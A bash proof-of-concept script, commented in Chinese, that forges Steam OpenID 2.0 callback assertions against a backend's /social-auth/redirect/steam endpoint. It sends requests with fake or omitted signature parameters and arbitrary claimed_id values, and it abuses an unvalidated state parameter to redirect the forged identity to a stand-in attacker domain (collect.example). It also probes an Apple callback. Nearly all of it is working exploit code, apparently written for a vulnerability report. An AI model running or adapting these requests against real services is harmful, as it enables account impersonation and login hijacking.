#!/usr/bin/env bash
# =============================================================================
# Steam OpenID 2.0 回调断言伪造：/social-auth/redirect/steam 完全不验签
# 服务端逻辑（从行为反推）：steamId = claimed_id.split('/').pop()
#   然后 302 -> <state>?steamId=<steamId>&provider=STEAM
# openid.sig / openid.signed / openid.assoc_handle / return_to / op_endpoint 全部不校验
# =============================================================================
# 前置：零凭据；无需真实 Steam 账号、无需浏览器、无 captcha、不受地理围栏限制
# 术语：BACK = 目标 API 后端；TENANT = host 参数（租户/站点标识）；EVIL = 验证者受控域名
# =============================================================================
set -u
BACK="${BACK:-https://<api-backend>}"
TENANT="${TENANT:-INDIGG}"
EVIL="${EVIL:-https://collect.example}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
enc(){ python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$1"; }

STATE="$EVIL/cb"
EP="$BACK/social-auth/redirect/steam"

echo "== [0] 阴性对照：不给任何 openid.* 参数 =="
curl -sk --noproxy '*' -A "$UA" -o - -w '\n%{http_code}\n' \
  "$EP?host=$TENANT&platform=WEB&state=$(enc "$STATE")"
# 期望 500 {"statusCode":500,"message":"Cannot read properties of undefined (reading 'split')"}
# 判读：路由真实存在，代码在取 claimed_id 之前就崩；不是 404/SPA 兜底

echo
echo "== [1] 主判据：伪造签名 + 任意 claimed_id =="
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null \
  "$EP?host=$TENANT&platform=WEB&state=$(enc "$STATE")"\
"&openid.mode=id_res"\
"&openid.claimed_id=$(enc 'https://steamcommunity.com/openid/id/76561197960287930')"\
"&openid.identity=$(enc 'https://steamcommunity.com/openid/id/76561197960287930')"\
"&openid.sig=AAAA"\
"&openid.signed=x"\
"&openid.assoc_handle=1"\
"&openid.response_nonce=1" \
  | grep -iE '^(HTTP/|location:)'
# 期望：HTTP/2 302
#       location: https://collect.example/cb?steamId=76561197960287930&provider=STEAM

echo
echo "== [2] 任意性：任意 steamId / 任意域名 / 任意 scheme =="
for cid in \
  'https://steamcommunity.com/openid/id/76561198000000001' \
  'https://steamcommunity.com/openid/id/abc' \
  'http://x/1' \
  'https://evil.example/openid/id/76561197960287930'; do
  printf '%-64s -> ' "$cid"
  curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null \
    "$EP?host=$TENANT&platform=WEB&state=$(enc "$STATE")&openid.mode=id_res&openid.claimed_id=$(enc "$cid")" \
    | grep -i '^location:' | tr -d '\r'
done

echo
echo "== [3] 整组签名参数省略：只留 mode=id_res + claimed_id =="
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null \
  "$EP?host=$TENANT&platform=WEB&state=$(enc "$STATE")&openid.mode=id_res&openid.claimed_id=$(enc 'https://steamcommunity.com/openid/id/76561197960287930')" \
  | grep -iE '^(HTTP/|location:)'
# 期望同样 302 —— 证明不是「校验不过」，而是验签代码路径不存在

echo
echo "== [4] state 无白名单（开放重定向叠加） =="
for s in "https://<main-site>.evil.example/cb" "https://<main-site>@evil.example/"; do
  printf '%-48s -> ' "$s"
  curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null \
    "$EP?host=$TENANT&platform=WEB&state=$(enc "$s")&openid.mode=id_res&openid.claimed_id=$(enc 'https://steamcommunity.com/openid/id/76561197960287930')" \
    | grep -i '^location:' | tr -d '\r'
done

echo
echo "== [5] 同族旁证：Apple 专用回调 POST 分支同样把 code 封成 JWT 后 302 到 state =="
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null -X POST \
  "$BACK/social-auth/redirect-to-page-apple" -H 'Content-Type: application/json' \
  --data "{\"code\":\"FAKECODE2\",\"state\":\"$STATE\"}" \
  | grep -iE '^(HTTP/|location:)'
# 期望：302，Location: <EVIL>/cb?code=eyJhbGciOiJIUzI1NiIs...（payload 内含 code/state/iat/exp，无验签前置）

# =============================================================================
# 判读与边界
#  * [0] 500 只说明路由存在；真正的判据是 [1] 给出 claimed_id 后直接 302。
#  * 只有 [1]+[3] 同时成立，才能说「验签缺失」而不是「伪造的签名恰好能过」。
#  * steamId 取 claimed_id 末段，因此 claimed_id 整串可控 = steamId 整串可控。
#  * 本步只证明「可自称任意 Steam 身份 + 控制回调落点」；是否换得出本地会话，
#    取决于下游 steamId -> 账号映射端点（本条尚未定位，勿在报告里夸大）。
# =============================================================================